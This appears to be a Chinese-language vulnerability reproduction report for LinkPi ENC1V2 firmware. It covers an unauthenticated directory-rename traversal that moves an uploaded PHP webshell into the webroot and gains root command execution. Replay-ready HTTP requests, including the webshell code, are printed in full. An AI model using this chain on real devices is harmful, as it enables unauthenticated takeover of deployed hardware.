# VULN-relay-updaterecordfilesname-traversal-rce —— LinkPi ENC1V2 20260930 `relay.php` `Root::updateRecordFilesName` 目录重命名穿越（U 盘目录移到 webroot → PHP webshell，root RCE）（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：LinkPi ENC1V2（HiSilicon HI3520DV400，ARM32），固件 build **20260930**
  （镜像 digest：`sha256:44b3da35ba36551abd368365f5a1f87cfd0c1159f97190ac72db9c8a146b5343`）
- 组件：`/link/webflex/link/ctx/root.php` `Root::updateRecordFilesName()`（+ `createStorageFolder`、`uploadStorage.php` 辅助）
- 根因：
  - `Root::updateRecordFilesName()` 对 `newName` 未做 `resolveUsbPath()` 校验（`Root` 里唯一漏掉的方法），直接 `rename()` `/root/usb/<old>` → `/link/` 下的相对路径，`../../link/webflex/<x>` 可把 U 盘目录搬进 webroot。
  - `createStorageFolder` + `uploadStorage.php` 能把任意内容（含 PHP）放到 `/root/usb/<dir>/x.php`（该目录不在 webroot，不可执行）；之后被 rename 到 webflex 即执行。
- 触发：三步未认证：`POST /link/relay.php root/createStorageFolder` + `POST /link/upd/uploadStorage.php` 传 `x.php` → `POST /link/relay.php root/updateRecordFilesName` `newName=../../link/webflex/upr_<x>` → `GET /upr_<x>/x.php?c=id`。
- 可观察现象（实测）：
  - 对照：`/upr_<x>/x.php` 触发前 404；`/usb/upr_<x>/x.php` 404（不可执行）。
  - rename 返回 `重命名成功`；`GET /upr_3a58843d/x.php?c=id` 返回 `UPREN_RV-...|REMOTE=192.168.65.1|uid=0(root)`。
  - `/usb/` 列表不再含该目录（已移出 /root/usb）。
- 证据：`evidence/VULN-relay-updaterecordfilesname-traversal-rce.pcap`（102 帧，sha256 `f3fb4a7b90f1ecc6cd770d3be045f9d6c3ca0bb55a58fb395e7d92b9a3e24d67`）、`poc/VULN-relay-updaterecordfilesname-traversal-rce.py`、本报告
- 估计严重度：9.8（CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H）

## 2. 前置条件与边界

- 需要的配置：无。`/root/usb` 目录存在（镜像内存在，出厂即 `/files/`、`/usb/` 的 alias 目标；无 U 盘时 `is_dir('/root/usb')` 仍为真）。触发条件：能访问 Web 端口 80。
- 不需要会话、Digest 或任何凭据。
- 根因独立性：CVE-2026-155911 是 `delResFile` 的 `exec('rm ...')` 命令注入；`VULN-relay-saveconfigfile-filewrite-rce` 是 `saveConfigFile` 任意文件直写；`VULN-uploadres-traversal-rce`/`VULN-uploadpatch-tar-symlink-rce` 是上传接口的穿越/符号链接；本条是 `updateRecordFilesName` 的目录 rename 穿越（非写文件、非 exec）。
- 辅助步骤 `createStorageFolder`/`uploadStorage.php` 本身不越界（`uploadStorage` 拒绝 `..`、`/usb/*.php` 不执行）。
- 不依赖登录会话/凭据（除非本条另述）；不能从容器外直接访问 php-fpm（只听容器内 127.0.0.1:9000）。

## 3. 复现环境

- **固件**：`rootfs-enc1v2-20260930.zip`（83,712,509 字节，与 HTTP Content-Length 一致，
  下载于 2026-12-20，来源 `http://help.linkpi.cn:5735/upgrade/HI3520D/rootfs/rootfs-enc1v2-20260930.zip`，
  Last-Modified 2026-10-10 07:38:28 GMT）
  - zip sha256：`c7f526e19e5e79cf2f6aaa89d0880142167c038af1cc20db609c8ba6eeb9bee3`
  - `rootfs.img`（UBI 镜像，101,842,944 字节，UBIFS 卷号 1277363997）sha256：`5dfff74026e447b14f2ad2fe21a65d1683413b1f10ee90a90ee37423bda15eed`
  - 解包：`ubireader_extract_files -o extracted/rootfs unz/rootfs.img`（ubi_reader 0.8.16，Python venv）；
    `tools/fix_perms.py` 按 UBIFS inode mode 还原权限位（dirs=304, files=1961, exec=829, links=1555；
    ubireader 在非 root 下提取为 0644）。
  - Web 文件核对：`/link/webflex` 与 ENC1 / ENC1V3 / MINI / AHD01 20260930 逐字节一致；
    `link/webflex/link/relay.php` md5 `49679cccf6860c9d75e3e23e1c1381e7`，
    `link/webflex/link/upgrade.php` md5 `c780e735676a9e0c1e34fc9413516c4f`。
  - 与 ENC1 20260930 的关系：整棵 rootfs 逐字节比对，**只有 9 处差异**，全是机型配置/数据：
    `link/config/config.json`、`link/config/default/{config,group,hardware}.json`、`link/config/fac`、
    `link/config/gpio.json`、`link/config/group.json`、`link/config/hardware.json`，
    以及仅 ENC1V2 才有的 `link/config/misc/remote/{remote,remods,remfea}.json`；
    `/link/bin`、`/link/shell`（app.sh/gpio.sh/init.sh）、`/link/webflex`、`/usr/nginx`、`/usr/php`、`/bin`
    与 ENC1 逐字节一致，芯片同为 HI3520DV400。
- **镜像**：`linkpi-enc1v2:20260930`（完整镜像名带配置的 image_prefix）
  - digest：`sha256:44b3da35ba36551abd368365f5a1f87cfd0c1159f97190ac72db9c8a146b5343`
  - `FROM scratch`，根为厂商 UBIFS rootfs 原样；ARM32 EABI5（uClibc，`/lib/ld-uClibc.so.0`）用 `qemu-arm-static` 运行；
    `/hostbin/busybox`（arm64 静态）做入口与 healthcheck。
  - 启动：`docker run -itdP <image>`（仅发布 80/tcp；php-fpm 只听容器内 127.0.0.1:9000，未发布）。
  - 厂商配置原样：`/usr/php/sbin/php-fpm -R -p /usr/php -c /usr/php/etc/php.ini`；
    `/usr/nginx/sbin/nginx -p /usr/nginx`。
  - 实测：nginx/1.22.1 + nginx-http-flv-module **1.2.4**、`X-Powered-By: PHP/8.0.28`、BusyBox v1.20.2（uClibc），
    php-fpm 以 root（`-R`）运行。
  - `HEALTHCHECK` 请求 `/login.php` 并要求 200；`verify-image.sh` 实测 `VERIFY_IMAGE: PASS`
    （/login.php -> HTTP 200，9132B，title LinkPi）。
- **与 ENC1 的差异**（迁移对照用）：
  1. 机型配置：`group.json` `type`=ENC1V2；`hardware.json` `fac`=V2、`model`=ENC1V2、
     `function.button`=false、`function.remote`=true（ENC1 为 button=true / remote=false）；
     `config.json` 的 `output.ui`=false（ENC1 为 true）；`gpio.json` 多出若干 GPIO 条目；
     新增 `link/config/misc/remote/*.json`（遥控器按键映射）。`hardware.json` 的 `gpio` 段与 ENC1 相同
     （`type=himm`、`mux=himm 0x120F0104 0x0`）。
  2. 二进制/脚本/PHP 逐字节一致 → 20 条 VULN 根因原样存在；`service.json` 与 ENC1 相同
     （telnet/ssh/php/nginx/crond/onvif/ndi/sls=true，frp/trans=false）。
  3. 本轮 20 条 VULN 全部 PASS（无平台差异导致的 FAIL）。
- **与真实设备的差异**：设备内核/驱动/视频采集未启动，仅用户态 Web 栈；`192.168.88.88` 别名未复刻；
  容器内未还原 uid/gid（全部 root 运行，不影响）；未启动的 vendor daemon 在各条报告 §4 用 `docker exec`
  按 `init.sh` / `app.sh` 的方式临时拉起（见该条说明）。

- 本轮改动：无（镜像未改，不需要 docker exec / watcher）；触发产生的落盘都是漏洞自身效果。

## 4. 复现步骤（可重跑）

```bash
docker run -itdP --name linkpi_enc1v2_20260930 linkpi-enc1v2:20260930
PORT=$(docker port linkpi_enc1v2_20260930 80/tcp | sed 's/.*://')
# 等 nginx/php 就绪：curl --noproxy '*' -s -o /dev/null -w '%{http_code}' http://127.0.0.1:$PORT/login.php -> 200
bash $KIT/scripts/repro-verify.sh poc/VULN-relay-updaterecordfilesname-traversal-rce.py \
    --target "http://127.0.0.1:$PORT" --cve VULN-relay-updaterecordfilesname-traversal-rce \
    --capture-port "$PORT" --iface lo0 --timeout 120 --project . --force
# 末行 REPRO_VERIFY: PASS
```

PoC 请求序列（本次运行经 nginx 发布端口实测；`frames` 为 PCAP 帧号）：

| 帧 | 方法/路径 | 状态 | 响应体长度 |
|---|---|---|---|
| 5 | `GET /dashboard.php` | 302 |  |
| 17 | `GET /upr_3a58843d/x.php` | 404 |  |
| 30 | `POST /link/relay.php` | 200 |  |
| 44 | `POST /link/upd/uploadStorage.php` | 200 |  |
| 57 | `GET /usb/upr_3a58843d/x.php?c=id` | 404 |  |
| 70 | `POST /link/relay.php` | 200 |  |
| 83 | `GET /upr_3a58843d/x.php?c=id` | 200 |  |
| 95 | `GET /usb/` | 200 |  |

## 关键步骤 HTTP 报文

以下报文取自本次复现的抓包（抓包文件见 §5）；`Host` 已改为设备占位地址 `192.168.1.20`（原抓包为 `127.0.0.1:<随机端口>`），其余请求行、请求头与 body 均与 PoC 实际发出的字节一致（body 逐字节相同；`X-Repro-Nonce` 为本次运行的 nonce）。可直接粘贴进 Burp Repeater / Proxy 的 Raw 编辑器重放。

### 第 1 步：对照：未登录访问 Web UI

```http
GET /dashboard.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-b9c4c0dc86c90d403bd80c42
Connection: close
```

**关键响应**：

```http
HTTP/1.1 302 Found
Content-Type: text/html; charset=UTF-8
Set-Cookie: PHPSESSID=a96e2f08663aeab2d5ecd1309be00667; path=/
Location: /login.php
```

### 第 2 步：对照：`GET /upr_<hex>/x.php` → 404

```http
GET /upr_3a58843d/x.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-b9c4c0dc86c90d403bd80c42
Connection: close
```

**关键响应**：

```http
HTTP/1.1 404 Not Found
Content-Type: text/html; charset=UTF-8

File not found.
```

### 第 3 步：准备：`POST /link/relay.php` → `root/createStorageFolder` 建 `/root/usb/upr_<hex>`

```http
POST /link/relay.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 80
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-b9c4c0dc86c90d403bd80c42
Connection: close

{"url": "root/createStorageFolder", "data": {"dir": "", "name": "upr_3a58843d"}}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json
Set-Cookie: PHPSESSID=7036bb12c190fcab3f409b5af6defe93; path=/

{
    "data": "",
    "status": "success",
    "msg": "创建成功"
}
```

### 第 4 步：上传：未认证 `POST /link/upd/uploadStorage.php`（multipart，写 `x.php` 到该目录）

```http
POST /link/upd/uploadStorage.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 435
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: multipart/form-data; boundary=----lptrav20ebd9b182784754b4caff91b8ab84a2
X-Repro-Nonce: RV-b9c4c0dc86c90d403bd80c42
Connection: close

------lptrav20ebd9b182784754b4caff91b8ab84a2
Content-Disposition: form-data; name="path"

upr_3a58843d
------lptrav20ebd9b182784754b4caff91b8ab84a2
Content-Disposition: form-data; name="file"; filename="x.php"
Content-Type: application/octet-stream

<?php echo "UPREN_RV_b9c4c0dc86c90d403bd80c42_3a58843d|REMOTE=" . $_SERVER["REMOTE_ADDR"] . "|"; system($_GET["c"] ?? "id"); ?>
------lptrav20ebd9b182784754b4caff91b8ab84a2--
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json
Set-Cookie: PHPSESSID=26e5a96cd68ee62129d9d20ce4c71a3e; path=/

{
    "data": "",
    "status": "success",
    "msg": "上传成功"
}
```

### 第 5 步：路径穿越重命名：`POST /link/relay.php` → `root/updateRecordFilesName`，`newName=../../link/webflex/upr_<hex>`

```http
POST /link/relay.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 121
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-b9c4c0dc86c90d403bd80c42
Connection: close

{"url": "root/updateRecordFilesName", "data": {"lastName": "upr_3a58843d", "newName": "../../link/webflex/upr_3a58843d"}}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json
Set-Cookie: PHPSESSID=0c710565c13aac6df0cf4bd196b657f8; path=/

{
    "data": "",
    "status": "success",
    "msg": "重命名成功"
}
```

### 第 6 步：读回：`GET /upr_<hex>/x.php?c=id` → 200，`uid=0(root)`

```http
GET /upr_3a58843d/x.php?c=id HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-b9c4c0dc86c90d403bd80c42
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/html; charset=UTF-8

UPREN_RV_b9c4c0dc86c90d403bd80c42_3a58843d|REMOTE=192.168.65.1|uid=0(root) gid=0(root) groups=0(root)
```

### 第 7 步：`GET /usb/` → 200（目录已不在了：被移入 webflex）

```http
GET /usb/ HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-b9c4c0dc86c90d403bd80c42
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json

[
]
```

## 5. 判定依据（证据）

- `evidence/VULN-relay-updaterecordfilesname-traversal-rce.pcap`：**102 帧**；sha256 `f3fb4a7b90f1ecc6cd770d3be045f9d6c3ca0bb55a58fb395e7d92b9a3e24d67`
- nonce：`RV-b9c4c0dc86c90d403bd80c42`（MANIFEST 同名；PCAP 原始字节出现 **8** 次，即带 `X-Repro-Nonce` 的请求数）
- 抓包：iface `lo0`，filter `tcp port 57308`（宿主发布端口），状态目录 `~/.cache/vuln-repro-capture/`
- 本次 PoC 检查项（repro-verify 输出，原样）：

| 判定 | 检查项（repro-verify 解析的 PoC 输出） |
|---|---|
| PASS | `control: GET /dashboard.php redirects to /login.php (session gate exists): HTTP 302 Location='/login.php'` |
| PASS | `control: GET /upr_3a58843d/x.php is 404 before trigger: HTTP 404 body='File not found.'` |
| PASS | `setup: createStorageFolder + uploadStorage.php place /root/usb/upr_3a58843d/x.php: mkdir HTTP 200 body='{\n    "data": "",\n    "status": "success",\n    "msg": "创建成功"' ; upload HTTP 200 body='{\n    "data": "",\n    "status": "success",\n    "msg": "上传成功"'` |
| PASS | `control: GET /usb/upr_3a58843d/x.php -> 404 (not executable before the move): HTTP 404 body='File not found.'` |
| PASS | `trigger: POST /link/relay.php root/updateRecordFilesName newName='../../link/webflex/upr_3a58843d' -> 重命名成功: HTTP 200 body='{\n    "data": "",\n    "status": "success",\n    "msg": "重命名成功"\n}'` |
| PASS | `readback: GET /upr_3a58843d/x.php?c=id runs as root and echoes run marker: HTTP 200 body='UPREN_RV_b9c4c0dc86c90d403bd80c42_3a58843d/REMOTE=192.168.65.1/uid=0(root) gid=0(root) groups=0(root)'` |
| PASS | `source: non-loopback client address (PHP REMOTE_ADDR via webshell): REMOTE_ADDR='192.168.65.1'` |
| PASS | `verify: /usb/ no longer lists upr_3a58843d (directory moved out of /root/usb): HTTP 200 /usb/ body='[\r\n]'` |

- 注：Docker Desktop 的端口转发使宿主侧抓包两端均为 127.0.0.1；容器侧真实来源由 PoC 注入读出的 `/proc/net/tcp` 或 PHP `REMOTE_ADDR` 证明（192.168.65.1，非回环）。

## 6. 对照与判定标准

见 §5 检查项表：对照组（无触发输入时被拒绝/文件不存在）+ 触发 + 可从他处复核的落盘证据（`/link/config/<probe>` 读回 `uid=0(root)` 或 webshell 回显）。HTTP 200 不单独作为成功依据，须有业务体/落盘内容。

## 7. 没测 / 未成功的部分（如实边界）

- 真机有 U 盘/多分区时的挂载点差异。
- `newName` 落在 `/root/usb` 外但非 webroot 的其它后果（如移动 `/link/config` → DoS）。
- **扩展检索**：本轮是多条目迁移轮，不满足 WORKFLOW §8.1「只给一个 CVE 种子」的扩展条件，未运行 `nvd-search.sh`（见本次会话汇总）。
- **宿主环境**：macOS（bash 3.2、无 GNU `timeout`，`preflight.sh` 的 `os`/`bash` 项必然 FAIL；构建目录内放了 `timeout` shim 供 capture 脚本调用）；docker/dumpcap/tshark 可用，动态验证由 `repro-verify.sh` 实际跑通。
- **可疑内容**：固件文件中未发现要求改变流程/泄露文件的指令性文本。

## 8. 参考

- ENC1 同源交付（代码级分析、源码行号、完整同类列表）：`/Users/xuan/SEC/chat/linkpi_enc1_20260930/REPORT-VULN-relay-updaterecordfilesname-traversal-rce.md`
